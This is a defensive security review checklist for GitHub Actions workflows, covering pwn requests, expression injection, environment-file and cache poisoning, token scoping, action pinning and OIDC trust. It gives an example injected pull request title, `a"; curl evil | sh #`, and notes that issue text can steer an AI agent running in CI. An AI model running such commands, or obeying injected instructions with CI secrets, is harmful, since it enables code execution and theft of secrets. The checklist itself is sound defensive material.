# Pack: GitHub CI/CD

Load for any change to `.github/workflows/`, `action.yml`, or a design that deploys with GitHub Actions. A check suggests where to look; it proves nothing on its own. Each line: the question, why it matters, and what good looks like.

## Triggers and untrusted code

- **Does a `pull_request_target`, `workflow_run` or `issue_comment` workflow check out or run code from the pull request?** Why: these run with the base repo's secrets and a write token, so building or testing the pull request's code (`ref: ${{ github.event.pull_request.head.sha }}`, `npm install`, `make`) runs an outsider's code with them. This is a "pwn request". Good: untrusted code runs only under `pull_request`; a privileged follow-up job reads its artifacts as data and never executes or unpacks them into the workspace.
- **Does an outsider's text reach a `run:` step through `${{ }}`?** Why: the expression is pasted into the script before the shell runs, so a pull request title like `a"; curl evil | sh #` runs. Risky values: `github.event.issue.title` and `.body`, `pull_request.title` and `.body`, `comment.body`, `review.body`, `head_commit.message`, `commits.*.message` and author names and emails, `github.head_ref`, `pull_request.head.ref` and `.label`. Good: pass the value through `env:` and use `"$TITLE"` in the script. The same applies to `actions/github-script` `script:`.
- **Is untrusted data written to `$GITHUB_ENV`, `$GITHUB_PATH` or `$GITHUB_OUTPUT`?** Why: a value with a newline sets extra variables, such as `BASH_ENV`, `LD_PRELOAD` or `NODE_OPTIONS`, that run code in later steps. Good: never write outside data there; if unavoidable, validate it against a strict pattern first.
- **Can a workflow that runs untrusted code write a cache that a release or deploy workflow restores?** Why: `pull_request_target` and `issue_comment` jobs run in the default branch's cache scope, which every branch and tag can restore from, so a poisoned cache runs inside the privileged job. Good: no cache writes in workflows that run outside code; release jobs build without restoring shared caches.
- **Can outsiders trigger an AI agent in CI, for example by commenting or opening an issue?** Why: the issue text can carry instructions the agent follows with the job's token and secrets. Good: trigger only for `author_association` of OWNER, MEMBER or COLLABORATOR; a read-only token; no secrets; a tool allow-list; see the Rule of Two in the llm-agents-mcp pack.

## Tokens, secrets and runners

- **Does the workflow set `permissions:`?** Why: without it the `GITHUB_TOKEN` gets the repo or org default, which may include write to contents, packages and pull requests. Good: `permissions: {}` or `contents: read` at the top, and per-job grants only where needed.
- **Does `actions/checkout` set `persist-credentials: false`?** Why: by default the token is saved in `.git/config`, where later steps, or an uploaded artifact of the workspace, can read it. Good: `persist-credentials: false` unless the job pushes.
- **Does a reusable workflow call use `secrets: inherit`?** Why: it hands every secret to the called workflow. Good: pass only the named secrets it needs.
- **Do self-hosted runners serve a public repo or pull requests from forks?** Why: an outsider's job can persist on the machine and reach the internal network. Good: GitHub-hosted or ephemeral, isolated runners; approval required for outside contributors' workflows.
- **Are secrets used in jobs that print them or pass them on the command line?** Why: masking misses transformed values (base64, JSON), and command lines are visible to other processes. Good: pass secrets through `env:`; never echo or transform them in logs.

## Supply chain

- **Is every third-party action pinned to a full 40-character commit SHA?** Why: tags and branches can be moved to malicious code, as in the March 2025 `tj-actions/changed-files` compromise. Good: `uses: owner/action@<sha> # v4.1.0`, kept current by Dependabot or Renovate; `docker://` images pinned by digest.
- **Does the workflow download and run scripts (`curl … | sh`) or install tools without a fixed version and checksum?** Good: pinned versions with checksum verification.

## Cloud trust (OIDC)

- **Does a cloud role trust GitHub's OIDC tokens with a broad `sub`?** OIDC lets a workflow get short-lived cloud credentials with no stored key. Why: `StringLike` with `repo:<org>/*`, `repo:<org>/<repo>:*` or `*`, or no `sub` condition, lets any branch, pull request or repo assume the role. Good: `StringEquals` on `token.actions.githubusercontent.com:aud` = `sts.amazonaws.com` and on `sub` = `repo:<org>/<repo>:environment:production` or `repo:<org>/<repo>:ref:refs/heads/main`. The same applies to GCP workload identity attribute conditions and Azure federated credentials.
- **Is `id-token: write` granted only to the job that deploys?** Good: per-job, never at the top level of a workflow that also runs untrusted code.

## Deploys and merges

- **Do deploy environments have protection rules?** Good: required reviewers, a deployment branch policy, and secrets scoped to the environment rather than the repo.
- **Can a bot or workflow approve or merge changes?** Why: "Allow GitHub Actions to create and approve pull requests", or auto-merge without required reviews, lets code reach main without a person. Good: branch protection or rulesets requiring a human review and code owners; Actions cannot approve.
